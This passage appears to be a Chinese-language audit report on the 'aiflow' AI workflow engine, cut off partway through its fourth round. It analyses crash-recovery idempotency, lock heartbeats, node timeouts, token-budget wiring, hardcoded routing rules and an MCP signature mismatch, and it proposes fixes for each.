- `aiflow/core/summary.py`（任务总结生成）
- `aiflow/core/skill.py`（skill prompt 加载）

> 本轮是项目**最关键的一批代码**。以下结论对前两轮的假设做了大量证实、修正和升级。

---

## 【认知更新】

### 更新 R1-1（吞异常放大）：**部分推翻**——`runner.py` 的 `except` 并非 `pass`，而是记录后标 failed，比预想好；但 daemon 层的吞异常问题依然成立

第一轮我基于 `PROGRESS.md` 的“`runner.py` 里仍有个别 `except Exception: pass`”做了风险假设，第二轮在 `daemon.py` 中发现了结构性吞异常。本轮看到 `runner.py` 的异常处理实际是：

```python
except Exception as e:
    import traceback
    merged = _load_merged_state(db_path, task_id)
    merged["error"] = str(e)
    merged["traceback"] = traceback.format_exc()
    state.update_task(db_path, task_id, status="failed", current_node="error", finished=True, state=merged)
```

这是**正确行为**：记录 traceback、标 failed、保存到 state。`summary.write_summary_artifact` 外层虽然有 `except Exception: pass`，但注释明确说明“摘要失败不影响任务成功”，且摘要生成是纯规则、无副作用的，这个豁免是合理的。**因此，`PROGRESS.md` 对 `runner.py` 吞异常的描述可能指的是更早的版本，或指的是 daemon 层的吞异常被错误归因。** 但 `daemon.py` 的 `daemon_loop` 中的 `except Exception: pass` 依然是一个真实的结构性问题（第二轮结论 A 维持），它会把 `poll_once` 内部任何异常静默吞掉，导致 daemon 在持续失败时对外表现为“running”但实际无法消费任务。

### 更新 R1-2（副作用幂等/checkpoint 形似神不似）：**证实，且比预想更严重**

`run_workflow_sync` 的重放逻辑是：每次循环重新 `_load_merged_state`，如果 `node_name in merged["completed_nodes"]` 就 `continue`。这意味着 **“已完成节点的副作用不会被重新执行”**——这是 durable execution 的基本语义。但问题出在**“完成”的判定时机**：

```python
delta = fn(merged)              # ← 节点执行（可能带有副作用，如 apply_patch、deploy）
...
merged.update(delta)
merged["completed_nodes"].append(node_name)   # ← 之后才标记完成
_save_merged_state(db_path, task_id, merged)
```

如果 `fn(merged)` 内部**已经完成了副作用**（例如 `apply_patch` 把文件写入了磁盘），但在 `_save_merged_state` 持久化 `completed_nodes` 之前进程崩溃，那么下次恢复时，该节点**会被重新执行**。对于 `apply_patch`，`_restore_applied_backup` 只在 `_retry_from` 路径中被调用，**在崩溃恢复路径中不会被调用**。这意味着：

1. 第一次执行 `apply_patch` → 文件被修改 → 崩溃（在 `_save_merged_state` 之前）。
2. 恢复时 `apply_patch` 不在 `completed_nodes` 中 → 重新执行。
3. `apply_patch` 基于已经修改过的文件再次应用 patch → **可能失败（patch 上下文不匹配）**，或者**重复应用**（如果 patch 是幂等的追加操作）。

**这是“at-least-once 副作用”的经典问题。** AWS Durable Execution 文档明确说明：“Steps have at-least-once execution semantics by default... your business logic must be idempotent to handle potential retries before completion.”aiflow 的 `apply_patch`、`deploy`、`scp_put` 等节点**没有声明自己是幂等的**，`runner` 也没有要求节点提供幂等键或前置条件检查。`completed_nodes` 的 checkpoint 只覆盖了“成功完成后”的状态，没有覆盖“副作用已发生但完成标记未持久化”的窗口。

### 更新 R1-3（heartbeat 缺位）：**证实，`heartbeat()` 函数存在但从未被调用**

`state.py` 中定义了 `heartbeat(db_path, resource_id, task_id, lease_minutes=10)`，但在 `runner.py` 中 **`heartbeat` 从未被调用**。`acquire_lock` 在 `run_workflow_sync` 开头调用一次，`lease_minutes=30`，之后整个工作流执行期间**没有任何续租**。这意味着：

- 如果一个工作流运行超过 30 分钟（在 Deep Track 中完全可能：`deploy` 超时 600s、`debug_jlink` 超时、`verify` 循环），锁会在执行中途过期。
- 如果此时另一个进程（daemon 或 CLI）尝试 `acquire_lock`，它会看到 `lease_expires_at <= now`，**抢占锁**，尽管原任务仍在运行。
- 原任务在 `finally` 中 `release_lock`，但 `release_lock` 的 SQL 是 `DELETE ... WHERE resource_id = ? AND task_id = ?`，如果锁已被新任务持有，`rowcount` 为 0，`release_lock` 返回 `make_failure`——原任务会**静默失败**（`finally` 中的返回值被忽略），而新任务已经持锁，两个任务并发修改同一项目。

**这是一个真实的竞态条件。** 分布式锁的通用最佳实践是“短租约 + 独立心跳线程”（例如 30s 租约、10s 心跳）[reference:1]，心跳必须与任务执行解耦。aiflow 当前是“30 分钟租约 + 零心跳”，等于把锁的有效期绑定在“任务必须在 30 分钟内完成”这个未声明的假设上。

### 更新 R2-1（`start_workflow` 签名不匹配）：**证实，且 MCP 层的错误处理会放大问题**

`runner.start_workflow` 的签名是 `(db_path, workflow_name, project, params, intent)`，`mcp_server.py` 的签名是 `(name, project, params, db, intent)`。`CLAUDE.md` 写的是 `start_workflow(workflow_name="auto", intent="debug_crash", symptom="<原话>", profile="<路径>")`。

**三处名称不一致**：`name` vs `workflow_name`；`symptom` 和 `profile` 不在签名中；`workflow_name="auto"` 的用法暗示了一个字面量 `"auto"`，但 `runner.start_workflow` 内部确实处理了 `if workflow_name == "auto":`——所以 `"auto"` 会被正确路由，但 `symptom` 和 `profile` 只能通过 `params` 传递。

如果 CC 严格按 `CLAUDE.md` 的字面签名调用，MCP 网关会返回 `invalid_arguments`，因为 `symptom` 和 `profile` 是未知键。MCP 的标准行为是在错误详情中携带工具的完整期望签名[reference:2]，CC 理论上可以从错误中恢复，但**第一次调用必然失败**，这违反了 `VISION.md` G3“完整闭环”的体验承诺——一个从未见过项目的用户第一次尝试排错，CC 的第一枪就卡在参数名上。

### 更新 R2-4（SQLite WAL/busy_timeout）：**部分推翻**——`_connect` 已正确设置 WAL 和 busy_timeout，但 `immediate=True` 路径的 `BEGIN IMMEDIATE` 与 WAL 的交互需要审视

`state.py` 的 `_connect` 确实设置了 `PRAGMA journal_mode=WAL` 和 `PRAGMA busy_timeout=5000`，每个连接都设置。这是正确的做法（busy_timeout 是连接级设置，必须逐连接配置[reference:3]）。`immediate=True` 路径使用 `isolation_level=None` + `BEGIN IMMEDIATE`，确保在 SELECT-then-write 场景中立即获取写锁，消除竞态。`acquire_lock` 和 `claim_task` 使用了 `immediate=True`，这是正确的原子化设计。

**但存在一个需要确认的细节**：`_connect` 的非 immediate 路径在 `yield conn` 之后 `conn.commit()`，但 `state.init_db` 使用 `conn.executescript(SCHEMA_SQL)`，`executescript` 在 `isolation_level` 非 None 时会**先提交 pending 事务**再执行脚本。这是 Python sqlite3 的已知行为，通常无害，但意味着 `init_db` 的建表语句不在同一个事务中。对于建表（幂等）这不是问题，但需要确认 `init_db` 与并发访问的时序——如果 daemon 在 `init_db` 完成前就开始 `poll_once`，可能会遇到“表不存在”。`_ensure_db` 在入口层调用，但 daemon 的 `recover_on_startup` 在 `start_daemon` 中于 `daemon_loop` 之前执行，而 `start_daemon` 由 `_cmd_daemon_start` 调用，`_cmd_daemon_start` 之前有 `_ensure_db(db)`。所以时序是安全的，只要 `_ensure_db` 的 `init_db` 完成建表即可。

### 新增 R3-1：`_apply_retry` 的回滚只覆盖 `apply_patch`，`deploy` 等有副作用节点没有回滚语义

`_apply_retry` 的逻辑是：当回退目标在 `apply_patch` 之前或等于它时，调用 `_restore_applied_backup` 把工作区恢复到 patch 应用前。但**如果回退目标在 `deploy` 之前**（例如 `verify` 失败回退到 `propose_fix`），而 `deploy` 已经执行过（二进制已经烧写到目标板），`_apply_retry` **不会撤销 deploy**。这意味着：

1. `deploy` 成功，二进制已烧写到 MCU。
2. `verify` 失败，回退到 `propose_fix`。
3. `apply_patch` 重新执行（新的 patch），`build_cross` 重新构建，`deploy` 重新烧写。
4. **但第一次 `deploy` 的副作用（已烧写的固件）没有被显式撤销**——虽然第二次 `deploy` 会覆盖它，但如果第二次 `deploy` 之前进程崩溃，目标板会停留在“第一次 deploy 的固件 + 新 patch 的源码”这种不一致状态。

这不是一个立即会导致错误的 bug，而是一个**状态一致性缺口**：`_apply_retry` 假设“只有 `apply_patch` 有需要回滚的副作用”，但 `deploy`（以及 `scp_put`、`git_commit`）同样有持久副作用。回滚语义应该由节点**自己声明**（例如节点返回 `_side_effects: ["workspace", "target_device"]`），而不是由 runner 硬编码 `"apply_patch"` 这个字符串来推断。

### 新增 R3-2：`select_workflow` 的规则是硬编码的，与“拒绝硬编码”的核心原则存在张力

`workflow_engine._SELECT_RULES` 是一个硬编码的列表：

```python
_SELECT_RULES = [
    ("debug_crash", ("mcu-",), "mcu_debug_crash"),
    ("debug_crash", ("linux-", "qt-"), "qt_debug_crash"),
    ("git_merge", None, "git_merge"),
]
```

虽然这里的“硬编码”是关于**工作流名称**而非“死机/卡死”这类领域词汇，但它仍然违反了 `ARCHITECTURE.md` §1.2 的精神：“坚决杜绝在核心代码中写死行业关键词、芯片型号、口语化词汇”。`mcu-`、`linux-`、`qt-` 是**项目类型前缀**，属于领域知识。如果用户有一个 `freertos-` 项目或 `zephyr-` 项目，`select_workflow` 会返回 `None`，`start_workflow` 报 `cannot select workflow`——用户必须手动指定 workflow 名，或者修改核心代码。**配置驱动的选链规则**（放在 `profiles/` 或 `skills/` 中）才是与“防硬编码”原则一致的做法。

### 新增 R3-3：`summary.py` 是纯规则生成，但 `_STATE_SUMMARIZERS` 的硬编码 workflow 名称同样存在扩展性问题

`_STATE_SUMMARIZERS` 是一个按 workflow 名称索引的字典。新增一个 workflow 时，必须同时添加一个 summarizer，否则 fallback 到 `_state_summary_generic`（只列出状态键名）。这不是错误，但意味着**摘要质量与 workflow 名称硬绑定**。一个更可扩展的设计是让每个 workflow 的 YAML 声明自己的 `summary_template` 或 `summary_fields`，summary 模块从 YAML 读取，而不是维护一个平行的 Python 字典。

### 新增 R3-4：`recover_running_tasks` 的“只识别不执行”设计是合理的，但 daemon 的恢复策略存在“无限重试”风险

`recover_running_tasks` 返回孤儿任务列表，daemon 的 `recover_on_startup` 对每个孤儿调用 `run_workflow_sync`。如果孤儿任务的失败是**确定性的**（例如 profile 文件被删除、某个节点每次必崩），`run_workflow_sync` 会标 failed 并返回，daemon 不会无限重试——**因为 `run_workflow_sync` 内部的 `except` 会标 failed**。但这里有一个微妙之处：`recover_running_tasks` 只识别 `updated_at < now - stale_seconds` 的任务，如果 `run_workflow_sync` 在恢复过程中又崩了（例如节点内部的硬崩溃，如 `os._exit()`），任务会再次变成孤儿，下次 daemon 启动时再次尝试。**如果崩溃是幂等的**（每次都崩在同一位置），daemon 每次启动都会重试一次，但不会无限循环（因为一次启动只重试一次）。这个行为可以接受，但**没有记录“已尝试恢复多少次”**，如果用户连续重启 daemon，每次都会重新尝试，可能造成副作用重复。`retry_count` 字段存在于 `tasks` 表中，但 `recover_running_tasks` 和 `run_workflow_sync` 都没有使用它来限制恢复重试次数。

### 新增 R3-5：`workflow_engine.get_workflow` 在节点未注册时抛 `WorkflowError`，但 `run_workflow_sync` 的 `_resolve_workflow` 没有捕获这个异常

```python
def _resolve_workflow(name):
    from aiflow.core import workflow_engine
    return workflow_engine.get_workflow(name)
```

`get_workflow` 在 YAML 存在但节点未注册时抛 `WorkflowError`。`run_workflow_sync` 的 `_resolve_workflow` 调用没有 try/except，所以 `WorkflowError` 会冒泡到 `run_workflow_sync` 的顶层 `except Exception`，被标 failed 并记录 traceback。**行为是正确的**（任务失败，不假装成功），但错误类型是通用的 `failed`，而不是更具体的 `env` 或 `workflow` 错误。对于 CC 来说，`failed` 没有携带足够的信息来区分“工作流定义错误”和“节点执行错误”。`result.py` 的错误类型枚举中有 `env`、`build`、`deploy` 等，但没有 `workflow` 类型，这是一个小的契约缺口。

### 新增 R3-6：`token_used` 的累加路径缺失——`update_task` 支持 `token_used_delta`，但节点层没有地方调用它

`state.update_task` 有 `token_used_delta` 参数，`runner.run_workflow_sync` 在每个节点执行后读取 `t_now.data["token_used"]` 来检查预算。但**在本批代码中，没有任何节点或 runner 逻辑调用 `update_task(..., token_used_delta=N)`**。`summary.py` 也读取 `task['token_used']`，但如果从未被更新，它永远是 0。这意味着 **token 预算刹车机制在数据层面是空的**：`used` 永远是 0，`used > budget` 永远为 False，`g-token-budget` gate 永远不会触发。`ARCHITECTURE.md` §3 承诺的“预算刹车”在代码中**没有接线**。节点（尤其是 `classify_symptom`、`analyze_crash`、`propose_fix` 等调用 LLM 的节点）需要返回 `token_used_delta`，由 runner 调用 `state.update_task` 累加。这是一个**高严重度的功能缺口**，因为 G5“token 可控”是 aiflow 的核心卖点之一。

### 新增 R3-7：`run_workflow_sync` 的节点执行没有超时隔离

`fn(merged)` 直接调用，没有超时包装。如果某个节点内部阻塞（例如 `ssh_run` 的 `timeout` 参数由节点自己处理，但节点本身可能陷入无限循环，或 `debug_jlink` 的子进程卡死），整个工作流会永久挂起。`lease_minutes=30` 的锁会在 30 分钟后过期，但任务状态仍然是 `running`，`recover_running_tasks` 会在 60 秒 stale 后将其识别为孤儿，但如果 daemon 正在运行，`poll_once` 只处理 `created` 任务，不会自动恢复 `running` 孤儿——**孤儿恢复只发生在 daemon 启动时**。这意味着一个节点卡死的工作流，在 daemon 持续运行的情况下，会永久停留在 `running`，锁过期后其他任务可以抢占，但该任务本身永远不会被清理。**节点级超时**（例如 `signal.alarm` 或线程+join(timeout)）是必要的。

---

## 【最新结论】

### 结论 F（高）：工作流引擎**不具备生产级的 durable execution 语义**，checkpoint 只覆盖“成功完成后”的状态，未覆盖“副作用已发生但完成标记未持久化”的窗口

证据链：
1. 节点副作用发生在 `fn(merged)` 内部，`completed_nodes` 在副作用之后才持久化。
2. 崩溃窗口内，副作用已发生，但 checkpoint 未记录。
3. 恢复时节点被重新执行，`apply_patch` 可能重复/失败，`deploy` 可能重复烧写。
4. `_restore_applied_backup` 只在 `_retry_from` 路径调用，**崩溃恢复路径不调用**。

AWS Durable Execution 的语义是：SDK 在重放时返回 checkpointed 结果而不重新执行已完成步骤，但**步骤本身必须是幂等的**以处理“完成前重试”。aiflow 的节点没有幂等契约。LangGraph 的 checkpointer 也存在同样的批评：“checkpointing is not production-grade durability... the checkpointer saves state, but no automatic failure detection, no automatic resumption, no duplicate execution prevention”[reference:5]。aiflow 比裸 LangGraph checkpointer 多了一层 `run_workflow_sync` 的循环恢复，但**副作用幂等**这一层是缺失的。

**严重度：高。** 这不是一个可以推迟到阶段 17 的优化项，而是**在真实硬件上重复 deploy/apply_patch 可能导致设备损坏或代码库污染**的正确性问题。缓解措施不一定要做完整的 durable execution 引擎，但至少需要：
- 节点声明副作用类型（`workspace` / `target_device` / `remote` / `none`）；
- runner 在重试/恢复前根据副作用类型执行补偿动作（`apply_patch` 已有 `_restore_applied_backup`，`deploy` 需要类似机制或显式标记“deploy 是幂等的覆盖操作”）；
- 或者，在节点执行前先持久化 `_side_effect_pending` 标记，完成后清除，恢复时检测并决定是否回滚。

### 结论 G（高）：token 预算刹车**数据层未接线**，`token_used` 永远为 0，G5 承诺在代码中未兑现

`update_task` 支持 `token_used_delta`，但 `runner.py` 和本批所有节点代码中**没有调用者**。`summary.py` 读取 `token_used`，但值恒为 0。`g-token-budget` gate 的触发条件是 `used > budget`，`used` 恒为 0，永远不会触发。`ARCHITECTURE.md` §3 的“预算刹车”是 aiflow 相对于 CC+DS 的核心差异化能力之一，当前实现是**声明存在但数据管道断开的空壳**。

**严重度：高。** 需要节点层（LLM 调用节点）返回 `token_used_delta`，runner 在执行 `merged.update(delta)` 时同步调用 `state.update_task(..., token_used_delta=delta.get("token_used_delta", 0))`。如果节点是纯规则、不调 LLM，可以返回 0。当前 `_state_summary_debug_crash` 读取 `analyze.get('tokens_used', 0)`，说明节点内部**记录了** token 使用量，但没有传播到 `tasks.token_used`。这是一个**数据流断裂**，不是功能缺失，修复成本相对低，但影响核心卖点。

### 结论 H（高）：资源锁的 heartbeat 函数存在但零调用，30 分钟租约 + 无续租 = 长任务锁过期竞态

`heartbeat()` 定义在 `state.py` 中，`runner.py` 从未调用。`acquire_lock(lease_minutes=30)` 之后，工作流执行期间锁不会续租。Deep Track 工作流（`deploy` 超时 600s、`debug_jlink` 超时、`verify` 循环）可能超过 30 分钟，锁过期后另一个任务可以抢占，两个任务并发修改同一项目。

**严重度：高。** 修复方式：在 `run_workflow_sync` 中启动一个后台心跳线程，每 `lease_minutes/3` 分钟调用一次 `state.heartbeat(db_path, res_id, task_id, lease_minutes=30)`，任务结束时停止线程。或者，如果 aiflow 明确假设“单用户、单项目、任务不应超过 30 分钟”，需要在文档中**显式声明这个约束**，并在 `acquire_lock` 失败时给出清晰的用户指引（“上一个任务仍在运行，请等待或取消”）。当前是“约束未声明，失效模式静默”。

### 结论 I（中高）：节点执行无超时隔离，卡死节点会导致任务永久 running（daemon 场景下孤儿恢复只在启动时发生）

`fn(merged)` 没有超时包装。daemon 的 `poll_once` 只处理 `created` 任务，`recover_on_startup` 只在 daemon 启动时调用。一个节点卡死的工作流，在 daemon 持续运行期间，会永久 `running`，锁过期后其他任务可抢占，但该任务本身永不清理。

**严重度：中高。** 缓解：在 `run_workflow_sync` 中对 `fn(merged)` 使用线程 + `join(timeout)` 包装，超时则标 `failed` + `timeout` 错误类型。或者在 daemon 的 `poll_once` 中增加“检查 stale running 任务并标 failed”的逻辑（不只启动时检查）。

### 结论 J（中）：`select_workflow` 和 `_STATE_SUMMARIZERS` 的硬编码规则与“防硬编码”核心原则存在张力

`_SELECT_RULES` 硬编码 `mcu-`、`linux-`、`qt-` 前缀；`_STATE_SUMMARIZERS` 硬编码 workflow 名称。这些不是“死机/卡死”式的领域词汇，但仍然是**可配置知识被写死在核心代码**。扩展新项目类型或新 workflow 时，用户需要修改 Python 代码，而不是编辑 YAML。

**严重度：中。** 对于 `_SELECT_RULES`，建议移到 `workflow_engine` 从 `workflows/*.yaml` 的 `selection` 段读取，或放在 `profiles/` 配置中。对于 `_STATE_SUMMARIZERS`，可以在 workflow YAML 中声明 `summary_fields`，`summary.py` 从 YAML 读取字段列表并做通用渲染。

### 结论 K（中）：MCP 签名不匹配（R2-1）在 `runner.py` 层确认——`start_workflow` 的 `symptom`/`profile` 必须通过 `params` 传递，但 `CLAUDE.md` 写成顶层参数

`runner.start_workflow(db_path, workflow_name, project, params, intent)` 的 `params` 是 `dict`，`symptom` 和 `profile` 是 `params` 的键。`mcp_server.start_workflow(name, project, params, db, intent)` 同样如此。`CLAUDE.md` 的调用示例把 `symptom` 和 `profile` 写成顶层参数，**至少会产生 `invalid_arguments` 错误**。CC 可能会从错误中学习并修正，但第一次调用失败。

**严重度：中。** 修复方式：要么修改 `mcp_server.start_workflow` 的签名，显式接受 `symptom: str = ""` 和 `profile: str | None = None` 并内部注入 `params`；要么修改 `CLAUDE.md` 的示例为 `start_workflow(name="auto", intent="debug_crash", params={"symptom": "<原话>", "profile": "<路径>"})`。前者对 CC 更友好（扁平参数比嵌套 dict 更容易正确生成）。

---

## 【外部参考】

**【外部参考 10｜Durable Execution 的幂等契约：副作用必须由业务逻辑保证，而不是由 checkpoint 保证】**
AWS Durable Execution 文档明确：步骤默认是 at-least-once 语义，重放时 SDK 返回 checkpointed 结果而不重新执行已完成步骤，**但业务逻辑必须是幂等的**以处理“完成前重试”。使用 idempotency key 确保支付、数据库写入等操作即使步骤重试也只执行一次。Zenodo 的研究进一步指出：“preserving the model's original decision before executing external actions is essential for replay-safe recovery... alongside durable idempotency enforcement at the effect boundary”。
**与本项目比对**：aiflow 的 `apply_patch` 有 `_restore_applied_backup`，这是一个好的补偿机制，但只在 `_retry_from` 路径调用，**崩溃恢复路径不调用**。`deploy`、`scp_put`、`git_commit` 没有任何补偿或幂等声明。修复方向不是实现完整的 durable execution 引擎，而是引入**节点级副作用声明 + 补偿动作注册**：每个节点在 `fn(merged)` 返回时携带 `_side_effects` 字段，runner 在重试/恢复前根据 `_side_effects` 执行对应的补偿。`apply_patch` 的 `backup_manifest` 可以作为补偿的参考实现。

**【外部参考 11｜分布式锁的 heartbeat 必须与任务执行解耦，fencing token 是正确性边界】**
分布式锁最佳实践：使用短租约（如 30s）+ 独立心跳线程（如每 10s 续租），心跳线程与任务执行线程解耦[reference:9]。更关键的是 **fencing token**：锁的租约过期后，旧持有者的写操作必须被资源端拒绝，即使它“以为”自己仍持锁。纯租约机制无法防止“GC 暂停导致旧持有者在租约过期后继续执行”的双重执行问题[reference:10]。SQLite 作为单机锁后端在单用户场景下可以接受，但 **heartbeat 的缺失使租约机制形同虚设**。
**与本项目比对**：aiflow 的 `resource_locks` 表有 `heartbeat_at` 和 `lease_expires_at` 字段，`heartbeat()` 函数存在，但 `runner.py` 从未调用。`acquire_lock` 的 UPSERT 语义（过期可抢占）是正确的，但没有 heartbeat 意味着租约固定 30 分钟，无法适应长任务。**最小修复**：在 `run_workflow_sync` 中启动心跳线程，每 10 分钟（lease_minutes=30 的 1/3）续租。**更完整的修复**（如果未来引入多实例）：在 `tasks` 表或 `resource_locks` 中增加 `fencing_token`，`update_task` 的 WHERE 条件包含 token，旧持有者的写操作影响 0 行时立即停止。当前单用户单机场景下，心跳线程是优先级最高的修复。

**【外部参考 12｜LangGraph checkpointer 的教训：checkpoint 不等于 durable execution，缺少失败检测和重复执行预防】**
Diagrid 的分析指出：LangGraph 的 checkpointer 保存图状态，但“no automatic failure detection, no supervisor, no watchdog, no heartbeat mechanism”“no automatic resumption”“no duplicate execution prevention”“single-process execution”[reference:12]。Checkpointer 是低层构建块，把硬问题推给开发者。
**与本项目比对**：aiflow 比裸 LangGraph 多了 `recover_running_tasks` 和 daemon 的 `recover_on_startup`，这算是“自动恢复”的雏形。但 `recover_running_tasks` **只识别不执行**，daemon 的恢复只发生在启动时，运行中的 stale running 任务不会被 periodic 检查。且副作用幂等（结论 F）和心跳（结论 H）的缺口使得“恢复”本身可能制造重复副作用。aiflow 不需要变成 Temporal，但至少应该把“节点副作用声明 + 心跳 + stale running 的 periodic 清理”这三件事补上，才能声称具备“可工作的恢复语义”。

**【外部参考 13｜SQLite WAL + busy_timeout 的正确用法与本项目的实现一致，但长事务仍是边界】**
WAL 模式允许并发读 + 单写者，`busy_timeout` 是连接级设置，每个新连接都必须设置[reference:13]。`BEGIN IMMEDIATE` 用于 SELECT-then-write 的原子化，配合短事务和退避重试处理写写冲突[reference:14]。但 WAL “不是无限并发写”，长事务会让 `busy_timeout` 失效[reference:15]。
**与本项目比对**：aiflow 的 `_connect` 正确设置了 WAL 和 `busy_timeout=5000`，`acquire_lock`/`claim_task` 使用 `BEGIN IMMEDIATE`。**这一层的实现是扎实的。** 但 `run_workflow_sync` 的节点执行（`fn(merged)`）可能包含长时间的网络操作或硬件操作（`deploy`、`debug_jlink`），这些操作不在 SQLite 事务内，所以不会持有写锁。`_save_merged_state` 是短事务，写锁持有时间短。**SQLite 层的并发风险主要不在于锁冲突，而在于 heartbeat 缺失导致的长任务锁过期（结论 H）**。

**【外部参考 14｜MCP `invalid_arguments` 的标准行为：错误详情携带完整签名，调用方可修正】**
MCP 网关在参数不匹配时返回 `invalid_arguments`，错误详情包含工具的完整期望签名（“the same rendering discover_tools(format='signatures') produces”）[reference:16]。这意味着 CC 理论上可以从第一次错误中学习并修正调用。
**与本项目比对**：即使 CC 能从错误中恢复，第一次调用的失败体验仍然违反 G3“完整闭环”的承诺。且 `CLAUDE.md` 是“写死的指令”，CC 在后续对话中可能**不会重新阅读工具签名**，而是继续按 `CLAUDE.md` 的示例调用，导致每次 `start_workflow` 都失败。**签名对齐是低成本、高收益的修复**。

---

## 【本轮验证清单更新】

| 原编号 | 状态 | 本轮证据 |
|---|---|---|
| R1-1（吞异常放大） | **部分推翻** | `runner.py` 的 `except` 记录 traceback 并标 failed，是正确的；但 `daemon.py` 的 `daemon_loop` 仍静默吞异常 |
| R1-2（副作用幂等） | **证实 + 升级为结论 F** | 节点副作用先于 `completed_nodes` 持久化；崩溃恢复路径不调用 `_restore_applied_backup`；deploy/scp/git_commit 无补偿 |
| R1-3（heartbeat） | **证实为结论 H** | `heartbeat()` 存在但零调用；`lease_minutes=30` 无续租；长任务锁过期竞态 |
| R1-4（MCP context 开销） | 已量化，本轮不重新评估 | — |
| R1-5（workspace hash） | 未触及 | 需 `profile.py` 代码 |
| R1-6（语义分类评估） | 未触及 | 需 `classify_symptom` 及测试 |
| R1-7（jlink_device） | 未触及 | 需 adapter 代码 |
| R1-8（gate 后 write_paths） | 未触及 | 需 `apply_patch` 代码 |
| R1-9（verify 确定性） | 未触及 | 需 workflow 节点代码 |
| R2-1（MCP 签名不匹配） | **证实为结论 K** | `runner`/`mcp_server` 签名 vs `CLAUDE.md` 示例三处不一致 |
| R2-2（--db 默认值） | 本轮未新增证据，维持 | `state` 层不改变默认值问题 |
| R2-3（daemon 串行阻塞） | 维持 | `poll_once` 同步 `run_workflow_sync` |
| R2-4（WAL/busy_timeout） | **部分推翻** | `_connect` 已正确设置 WAL + busy_timeout=5000；`BEGIN IMMEDIATE` 用于原子写 |
| R2-5（--purge 删除旧痕迹） | 本轮未新增证据，维持 | — |
| **新增 R3-1** | **`_apply_retry` 回滚只覆盖 apply_patch** | `runner.py` `_apply_retry` 硬编码 `"apply_patch"` |
| **新增 R3-2** | **`select_workflow` 规则硬编码** | `workflow_engine._SELECT_RULES` 硬编码 `mcu-`/`linux-`/`qt-` |
| **新增 R3-3** | **`_STATE_SUMMARIZERS` 硬编码 workflow 名称** | `summary.py` 按名称索引字典 |
| **新增 R3-4** | **daemon 恢复重试无次数限制** | `recover_on_startup` 每次启动重试孤儿，`retry_count` 未用于限制 |
| **新增 R3-5** | **WorkflowError 未映射到具体错误类型** | `get_workflow` 抛 `WorkflowError`，runner 标 failed，CC 无法区分定义错误 vs 执行错误 |
| **新增 R3-6** | **token_used 数据管道断裂，预算刹车空壳（高）** | `update_task` 支持 `token_used_delta`，但 runner/节点零调用；`token_used` 恒为 0 |
| **新增 R3-7** | **节点执行无超时隔离，卡死任务永久 running（中高）** | `fn(merged)` 直接调用，无 timeout 包装；daemon 孤儿恢复只在启动时 |

> **下轮优先请求**：`aiflow/nodes/` 目录（至少 `classify_symptom`、`apply_patch`、`deploy`、`verify` 节点）、`aiflow/core/profile.py`（workspace hash 与 profile 解析）、`aiflow/tools/deploy.py` 与 `aiflow/tools/debug_jlink.py`（副作用与 adapter 抽象）。如果 `nodes/` 文件太多，优先发送 `classify_symptom` 及其测试、`apply_patch` 节点、`verify` 节点。


---

# Round 4｜审计批次：安全基座与配置解析层（paths / policy / locks / gate / profile / redact / textio / text_patch）

## 【文件列表】
- `aiflow/core/paths.py`（全局路径管理）
- `aiflow/core/policy.py`（安全策略三档 + 硬编码底线）
- `aiflow/core/locks.py`（锁接口存根，stage 6 占位）
- `aiflow/core/gate.py`（Gate 数据结构与答案校验）
- `aiflow/core/profile.py`（profile.yaml 加载与解析）
- `aiflow/core/redact.py`（脱敏层）
- `aiflow/core/textio.py`（编码回退读取）
- `aiflow/core/text_patch.py`（纯 Python unified diff 应用器）

> 本批是 aiflow 的“安全基座与配置解析层”。整体质量高于前几轮，但发现三处结构性风险，其中 `text_patch.py` 的原子性缺口直接关联到结论 F（副作用幂等）。

---

## 【认知更新】

### 更新 R2-2（`--db` 默认值 `.aiflow/` 违背无痕）：**部分修正**——无痕的实现是“profile 存工具侧 `data/`，但 DB 默认仍在项目侧 `.aiflow/`”，两者是两条独立的路径

`paths.py` 定义了 `DATA_DIR = TOOL_ROOT / "data"`、`WORKSPACES_DIR = DATA_DIR / "workspaces"`，`profile.py` 的 `resolve_profile_path` 优先查找 `cwd/.aiflow/profile.yaml`（旧项目兼容），然后扫描 `WORKSPACES_DIR` 下每个项目的 `profile.yaml` 并匹配 `project.root` 与当前 CWD。**profile 的无痕设计是正确的**：工具侧 `data/workspaces/<proj>/profile.yaml` 不污染项目目录。

但 `cli.py`/`mcp_server.py` 的 `--db` 默认值 `.aiflow/aiflow.db` **仍然在项目 CWD 下创建 `.aiflow/`**。这意味着：即使用户从未运行过 `aiflow init .`，只要 CC 调用了一次 `start_workflow(db=".aiflow/aiflow.db")`（默认值），项目目录下就会出现 `.aiflow/aiflow.db`。**profile 无痕，但 DB 有痕**——这是两条独立的路径，`ARCHITECTURE.md` 的“零污染”承诺在 DB 默认值上不成立。修复方向：将 `--db` 默认值改为 `paths.DATA_DIR / "workspaces" / <project_hash> / "aiflow.db"`，与 profile 的存放逻辑一致。

### 更新 R3-6（token_used 数据管道断裂）：**本轮未触及，但 `policy.py` 的 `ActionContext` 缺少 `token_used` 相关字段，说明 token 计量在安全层也没有被纳入**

`ActionContext` 有 `action`、`command`、`target_path`、`source_path`、`target_branch`、`workspace`、`project_root`，**没有 `token_used` 或 `budget` 相关字段**。安全层与 token 经济学是正交的，这本身不是错误，但说明 token 计量的接线工作完全没有被 start。结论 G（token 预算刹车空壳）维持，且严重度不降低。

### 更新 R3-1（`_apply_retry` 回滚只覆盖 apply_patch）：**`text_patch.py` 的原子性缺口使回滚问题进一步复杂化**

`text_patch.py` 的 `apply_unified_diff` 是**逐文件、逐 hunk 串行应用**的：

```python
for fp in file_patches:          # 逐文件
    ...
    for i in reversed(range(len(hunk_starts))):   # 逐 hunk
        ...
        if match_idx == -1:
            return False, f"hunk failed to apply: cannot find target lines in {new_path}"
        content_lines[match_idx : match_idx + len(old_lines)] = new_lines
    try:
        target_file.write_text('\n'.join(content_lines) + '\n', encoding='utf-8')
    except Exception as e:
        return False, f"failed to write {target_file}: {e}"
```

